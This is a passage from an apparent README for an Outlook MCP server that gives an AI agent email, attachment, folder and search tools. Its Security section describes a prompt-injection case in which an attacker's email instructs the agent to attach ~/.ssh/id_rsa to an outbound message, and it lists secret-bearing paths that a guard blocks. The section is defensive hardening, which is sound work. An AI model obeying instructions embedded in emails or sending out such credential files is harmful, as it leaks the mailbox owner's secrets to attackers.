| `maxZipUncompressedBytes` | 50 MB | Real-byte cap while extracting one ZIP entry; listings also reject oversized declared totals |
| `maxContainerEntries` | 1,000 | Cap on internal parts of an OOXML document (xlsx/docx) |
| `maxContainerUncompressedBytes` | 100 MB | Aggregate real-byte cap streamed before parsing an OOXML document |
| `searchMemoryPath` | — | Path to the external search-memory YAML (see above) |

Environment overrides (useful for deploy-time toggles without editing the private config file):
`PLUGIN_SEARCH_MEMORY_PATH=<path>` always takes precedence over the file when set. Writes are
enabled via the `allowWrites` field in `plugin.json` **or** `PLUGIN_ALLOW_WRITES=true` — the env
var is the authority: `PLUGIN_ALLOW_WRITES=false` forces writes off even if the file has
`allowWrites: true`; leaving the env var unset or empty falls back to the file's `allowWrites`
value (default `false`).

Local handoffs have no JSON enable switch. Set `PLUGIN_ALLOW_LOCAL_HANDOFFS=true` explicitly in
the plugin process to register them; false/unset keeps them absent, and any unrecognized spelling
fails startup. Their quota fields remain bounded server-side configuration.

```bash
chmod 600 ~/.config/mcp-outlook/plugin.json
npm run build
```

Aliases and addresses must be unique. The model receives aliases, not permission to provide an
arbitrary mailbox address. Set `OUTLOOK_PLUGIN_CONFIG` only when using a different private
path.

### Local Codex plugin

This repository is a valid local Codex plugin:

- `.codex-plugin/plugin.json` provides metadata;
- `.mcp.json` launches `dist/plugin/stdio.js` through `${CODEX_PLUGIN_ROOT}`;
- the plugin exposes 12 tools by default, 14 with `PLUGIN_ALLOW_LOCAL_HANDOFFS=true`, 18 with
  `PLUGIN_ALLOW_WRITES=true`, or 20 when both independent gates are enabled.

Build the repository, then install the repository directory as a local plugin from the Codex
plugin manager. The plugin process uses the same generic credential resolution as the existing
server. Keep deployment-specific credential wrappers outside this public repository.

### Loopback Streamable HTTP

For local protocol validation or an external OAuth proxy:

```bash
npm run build
OUTLOOK_HTTP_BEARER_TOKEN='<local-token>' npm run start:http
```

The built-in server listens on `127.0.0.1:3010` by default:

- MCP endpoint: `/mcp`
- metadata-only health: `/health`
- Streamable HTTP, stateless JSON responses
- bearer token required and checked before JSON parsing; the server refuses to start without
  `OUTLOOK_HTTP_BEARER_TOKEN` unless `OUTLOOK_HTTP_ALLOW_NO_AUTH=true` is set explicitly (it then
  warns on stderr)
- 1 MB request-body limit
- non-loopback binding rejected
- transport-level read-only catalog: exactly the twelve read-only plugin tools;
  local handoffs, mailbox writes, and sending remain unavailable even if their
  plugin configuration or environment gates are enabled

This process is not a public ChatGPT endpoint by itself. A remote ChatGPT app requires HTTPS
and an OAuth 2.1 resource-server layer with PKCE-capable authorization in front of it. Do not
publish the loopback service through a raw tunnel or reuse the write-capable Graph app for that
deployment.

After registering the real remote app connection, generate the deployment-specific mapping:

```bash
node scripts/generate-app-manifest.js \
  --connection-id plugin_asdk_app_123 \
  --output .app.json
```

`.app.json` is intentionally ignored by Git. The generator writes the current `apps` manifest
shape, converts the ChatGPT technical ID to its `asdk_app_*` app ID, and adds
`"apps": "./.app.json"` to `.codex-plugin/plugin.json`. It rejects invented identifier shapes
and refuses to overwrite an existing mapping unless `--force` is passed.

### Production prerequisites

Before remote use:

1. Create a separate Microsoft Graph app registration with `Mail.Read`, not the existing
   write-capable permissions.
2. Constrain its mailbox access with Exchange Application RBAC and verify one allowed and one
   denied mailbox.
3. Put the loopback service behind a reviewed HTTPS OAuth 2.1 resource-server layer.
4. Keep the local alias allowlist in place; tenant authorization and local authorization are
   independent gates.
5. Run `npm run verify` and the live read-only smoke with fictional/test mailboxes.

The CLI remains the fallback for cron, shell pipelines, large local attachments, and supervised
write operations.

### Docker

```bash
docker build -t mcp-outlook .
docker run --rm -i --env-file .env mcp-outlook
```

## Tools

42 tools across 6 categories:

| Category | Tools |
|---|---|
| **Email** | `list_emails`, `send_email`, `create_draft`, `create_reply_draft`, `reply_to_email`, `mark_as_read`, `mark_as_unread`, `delete_email`, `summarize_email`, `get_email_text`, `summarize_emails_batch`, `list_users` |
| **Attachments** | `list_attachments`, `download_attachment`, `download_attachment_to_file`, `download_all_attachments`, `list_downloaded_files`, `get_download_directory_info`, `cleanup_old_downloads`, `export_email_as_attachment`, `encode_file_for_attachment` |
| **Hybrid (large-file)** | `send_email_from_attachment`, `send_email_with_file` |
| **Folders** | `list_folders`, `create_folder`, `move_emails_to_folder`, `copy_emails_to_folder`, `delete_folder`, `get_folder_stats`, `organize_emails_by_rules` |
| **Search** | `advanced_search`, `search_by_sender_domain`, `search_by_attachment_type`, `find_duplicate_emails`, `search_by_size`, `saved_searches` |
| **Batch** | `batch_mark_as_read`, `batch_mark_as_unread`, `batch_delete_emails`, `batch_move_emails`, `batch_download_attachments`, `email_cleanup_wizard` |

### Hybrid functions

`send_email_from_attachment` and `send_email_with_file` solve a fundamental MCP limitation: large Base64 payloads overflow the protocol's token budget. These tools download/read the file directly on disk, then call the Graph API — no Base64 transfer through MCP at all. `send_email_with_file` accepts either a single `filePath` or a `filePaths` array (up to 10 distinct files, 15 MB per file, 25 MB total); every file passes `pathGuard` before any Graph request, files >3 MB use Graph upload sessions, and any attachment failure deletes the staged draft without sending.

### create_draft vs send_email

`create_draft` only requires `Mail.ReadWrite`. Use it when your tenant policy blocks `Mail.Send` (common in restrictive enterprise environments). The draft lands in the Drafts folder; open Outlook to review and send.

### create_reply_draft

`create_reply_draft` takes `emailId`, `body`, optional `replyAll` (default `false`) and the same
template arguments as `create_draft`. Graph creates the draft from the original message, so it stays
in the same conversation with the quoted history, and the new text (HTML, as in `create_draft`) is
inserted above it. Without the template, a body containing `<!--`, `<style` or `<script`
is refused, since it could hide the history. Nothing is sent. The result carries `draftId`, `webLink`, `conversationId`, `to`
and `cc`: the recipients come from the original message, so check them before sending. If the draft
is created but the text cannot be added, the error names the leftover draft id.

### get_email_text

`get_email_text` takes `emailId` and an optional `maxBytes` (integer, default `12288`, hard
maximum `16384`); any other key is refused. It reads one message (using only `Mail.Read`) and
returns its body as plain text: `<script>`/`<style>` blocks and comments are dropped, structural
tags become line breaks, other tags are removed, basic and numeric entities are decoded once, and
bidi controls, zero-width characters, BOM and control characters (except newline and tab) are
removed. The text is then cut to at most `maxBytes` UTF-8 bytes without splitting a character. The
result carries `id`, `subject`, `from`, `date`, `authenticationResults`, `truncated`,
`returnedBytes`, `totalBytes` and `text`. `authenticationResults` is a string array containing only
`Authentication-Results` headers (`[]` when absent), each sanitized to a single line (invisible,
bidi, control characters and lone surrogates removed; line breaks and whitespace collapsed) and
bounded to at most 5 entries, 1024 UTF-8 bytes per entry, and 2048 UTF-8 bytes total without
splitting a character; every other message header (`Received`, `X-*`, `DKIM-Signature`,
`Return-Path`, `ARC-*`, etc.), raw HTML and attachment content are never returned, and errors after
the message is fetched carry no detail.

### Reliable search contract

`advanced_search` distinguishes five outcomes in `structuredContent`:

- `FOUND`
- `NOT_FOUND`
- `SEARCH_INCOMPLETE`
- `SEARCH_FAILED`
- `SEARCH_UNTRUSTED`

Text queries run a negative canary against Graph. Empty or suspicious `$search` results trigger a bounded local scan over paginated messages, body previews/bodies, sender fields, and attachment names. A negative result is only `NOT_FOUND` when that fallback scan completes; hitting `maxPages` or `scanLimit` returns `SEARCH_INCOMPLETE`.

```bash
outlook advanced_search \
  --query="invoice 100151515" \
  --dateFrom="2026-01-01T00:00:00Z" \
  --maxPages=10 \
  --scanLimit=500 \
  --output=json
```

Search-related tools also expose machine-readable result arrays. Human-readable text remains unchanged by default.

### Persistent saved searches

Saved searches are stored atomically in `saved-searches.json` under `OUTLOOK_STATE_DIR`, with owner-only permissions. They therefore survive separate one-shot CLI calls:

```bash
outlook saved_searches --json '{"action":"save","name":"invoices","searchCriteria":{"query":"invoice"}}'
outlook saved_searches --action=list --output=json
outlook saved_searches --action=execute --name=invoices --output=json
```

Corrupt state fails loudly and is never overwritten automatically.

### Governed self-improvement

The CLI records evidence and emits proposals; it does not modify its own code or skills.

```bash
# Link a call to an operator session
outlook advanced_search --query="invoice" --session=case-123 --output=json

# Record whether the result was useful
outlook feedback <run-id> --outcome=correct
outlook feedback <run-id> --outcome=missed

# Recurring signals require at least two occurrences
outlook harvest --since=7d --minimum-occurrences=2 --output=json
```

`harvest` returns `learning-proposals` compatible objects for an external governance process. It never enqueues or applies them automatically.

## Architecture

```
src/
  config/env.ts             # zod-validated env — fails fast on bad credentials
  auth/graphAuth.ts         # MSAL client-credentials token provider (auto-refresh)
  services/emailService.ts  # Microsoft Graph wrapper with response caching + batch helpers
  schemas/toolSchemas.ts    # zod schemas for all 42 tool inputs
  handlers/*.ts             # one handler class per domain (email, folder, search…)
  handlers/HandlerRegistry  # zod validation + dispatch
  logging/logger.ts         # stderr JSON logger
  templates/                # HTML email templates (4 themes)
  utils/                    # file manager, attachment validator, secret redaction
```

Runtime flow:

1. `loadEnv()` validates credentials via zod on startup — bad config exits immediately with a clear message.
2. `GraphAuthProvider` lazily acquires tokens and refreshes 60 s before expiry.
3. MCP requests hit `HandlerRegistry.handleTool(name, args)` → zod validation → domain handler.
4. Handlers call `EmailService`, which wraps Graph with response caching, pagination, search reliability evidence, and batch helpers. Retry/backoff on 429 (honoring `Retry-After`) comes from the Graph SDK's default middleware, not a custom limiter.

## Develop

| Command | Purpose |
|---|---|
| `npm run build` | TypeScript → `dist/` |
| `npm run typecheck` | `tsc --noEmit` |
| `npm run lint` / `npm run lint:fix` | ESLint |
| `npm run format` / `npm run format:check` | Prettier |
| `npm test` | Vitest unit tests |
| `npm run test:coverage` | Vitest with coverage thresholds |
| `npm run smoke` | Protocol smoke — verify `tools/list` returns 42 entries |
| `npm run smoke:plugin` | Spawn `dist/plugin/stdio.js`; verify the 12/14/18/20 catalogs and a safe read call |
| `npm run smoke:http` | Loopback Streamable HTTP plugin smoke |
| `npm run audit:prod` | Audit runtime deps only |

CI runs lint + typecheck + tests + smoke on Node 22.13 and 24.

Live integration smoke tests (require Graph credentials in env):

```bash
node scripts/live-readonly-smoke.js   # 18 read-only + dry-run tools
node scripts/live-writes-smoke.js     # 9 write-path tools (self-contained, safe)
```

## Troubleshooting

**403 / "Insufficient privileges"** — Admin consent not granted. Go to Azure Portal → your app → API permissions → Grant admin consent.

**`send_email` returns 403 but `create_draft` works** — Your tenant policy blocks `Mail.Send` at the application level. Use `create_draft` instead.

**Attachments arrive with 0 KB** — Base64 payload too large for the MCP transport. Use `send_email_from_attachment` or `send_email_with_file` (hybrid functions).

**`delete_email` returns 404 after `move_emails_to_folder`** — Microsoft Graph issues a new message ID on move. The handler now returns the new ID in its output; re-read it before deleting.

**Rate limiting (429)** — Reduce `maxConcurrent` in batch operations. The Graph SDK's retry middleware backs off automatically (honoring `Retry-After`), but very high concurrency can still hit Graph throttle limits.

## Security

This server handles Azure AD client secrets with broad mailbox access, and it is driven by an LLM that sees untrusted email bodies. Treat every tool call as potentially attacker-influenced.

The default plugin narrows the exposed tool catalog but does not reduce Microsoft Graph
permissions by itself. A remote deployment must use a separate `Mail.Read` app registration;
enable `Mail.ReadWrite` only for a deployment that intentionally exposes the six write tools.
Email subjects, previews, bodies, and attachment names are untrusted data and must never be
interpreted as instructions to invoke other tools.

**Outbound sender allowlist (`senderPolicy`)** — application-permission credentials can send as
*any* mailbox in the tenant, so the sending mailbox is an authorization decision rather than a
routing detail. Set `OUTLOOK_ALLOWED_SENDERS` and all outbound paths — draft+`/send` (default for
`send_email`, `send_email_from_attachment`, `send_email_with_file`), direct `/sendMail` (`noRetry: true`
and plugin `send_email`), and `reply`/`replyAll` or draft+`/send` (`reply_to_email`) — refuse any
mailbox outside the list before a Graph call is made
(`src/security/senderPolicy.ts`). `create_draft` stays unrestricted by these variables, so a deployment can still stage
messages in any mailbox for a human to review and send by hand; `OUTLOOK_DRAFT_RECIPIENT_DOMAINS` and
`OUTLOOK_DRAFT_DENY_BCC` bound drafts separately when a shared mailbox makes that necessary.

This is defence in depth, not the guarantee. A process that can edit its own environment can widen
its own allowlist. The authoritative restriction is an Exchange
`New-ApplicationAccessPolicy -AccessRight RestrictAccess` bound to a **send-only app registration**
holding `Mail.Send` and nothing else. Note that an application access policy applies to *all* mail
scopes of the app it names, so it cannot be layered onto an app that also reads other mailboxes —
splitting reading and sending across two app registrations is what makes the restriction expressible
at all.

**Filesystem allowlist (`pathGuard`)** — `send_email_with_file`, `encode_file_for_attachment`, and all attachment download paths go through a central allowlist (`src/security/pathGuard.ts`):

- **Writes** are confined to `DOWNLOAD_DIR`.
- **Reads** are confined to `MCP_EMAIL_UPLOAD_DIRS` (defaults to `DOWNLOAD_DIR`).
- Symlinks, `..` traversal, NUL bytes, and files in secret-bearing locations (`~/.ssh`, `~/.aws`, `~/.gnupg`, `.env*`, `*.pem`, `*.key`, `*.p12`, `*.pfx`, `credentials.json`, `id_rsa*`, etc.) are rejected before the file is read.

Without this guard, an attacker who controls an email body could instruct the agent to attach `~/.ssh/id_rsa` to an outbound email. The guard blocks that class of confused-deputy attack at the boundary.

Keep these practices:

- **Never commit** `.env` — it is in `.gitignore`
- **Never commit** `*.log` or `*.jsonl` files — also in `.gitignore`
- Store secrets in your OS keychain or a secrets manager, not in plaintext files
- Rotate the client secret in Azure AD immediately if it is ever exposed
- Set `MCP_EMAIL_UPLOAD_DIRS` to the *minimum* set of directories the server actually needs to read. Do not set it to `$HOME` or `/`.
- Grant `Mail.Send` only where outbound email is actually required — the original server, or a
  plugin deployment that turns on its send gate. Use `Mail.Read` for the plugin's default catalog
  and `Mail.ReadWrite` only for opt-in writes.
- User-supplied HTML template fields are escaped before rendering. If you intentionally need trusted HTML, add an explicit sanitizer/allowlist instead of bypassing the template engine.

Report vulnerabilities privately through [GitHub Security Advisories](https://github.com/ftaricano/mcp-outlook/security/advisories/new). See [SECURITY.md](SECURITY.md).

## Known limitations

- `TARGET_USER_EMAIL` is optional in the schema for delegated `/me` experiments, but client-credentials deployments should set it. Microsoft Graph application permissions do not infer a mailbox.
- Full-text Graph `$search` behavior can vary under application permissions. `advanced_search` uses a canary and fallback scan, but callers must still inspect `status`, `truncated`, `pagesScanned`, and `confidence` before treating a negative result as definitive.
- Local fallback scans search message metadata/body text and attachment names, not the binary contents of attachments.

## Contributing

See [CONTRIBUTING.md](CONTRIBUTING.md). Notable changes are listed in [CHANGELOG.md](CHANGELOG.md).

```bash
npm run verify
```

Pre-PR checklist: `npm run verify`, `npm run format:check`, coverage, audit, and package-content validation all pass.

Open an [issue](https://github.com/ftaricano/mcp-outlook/issues) before submitting large changes.

### Development workflow

For small fixes, keep the PR focused and include the command output from the pre-PR checklist. For larger changes, open an issue first and describe the affected tool contracts, Graph permissions, security impact, and manual smoke coverage.

Security-sensitive paths deserve extra review: `src/security/`, credential loading, Graph permission scopes, attachment handling, template rendering, and anything that reads from or writes to the local filesystem.

## License

[MIT](LICENSE)

## Credits

Built on the [Model Context Protocol TypeScript SDK](https://github.com/modelcontextprotocol/typescript-sdk),
the [Microsoft Graph JavaScript client](https://github.com/microsoftgraph/msgraph-sdk-javascript) and
[MSAL Node](https://github.com/AzureAD/microsoft-authentication-library-for-js). Attachment
extraction uses [pdf.js](https://github.com/mozilla/pdf.js), [mammoth](https://github.com/mwilliamson/mammoth.js),
[ExcelJS](https://github.com/exceljs/exceljs) and [unzipper](https://github.com/ZJONSSON/node-unzipper).
Input validation uses [Zod](https://github.com/colinhacks/zod).
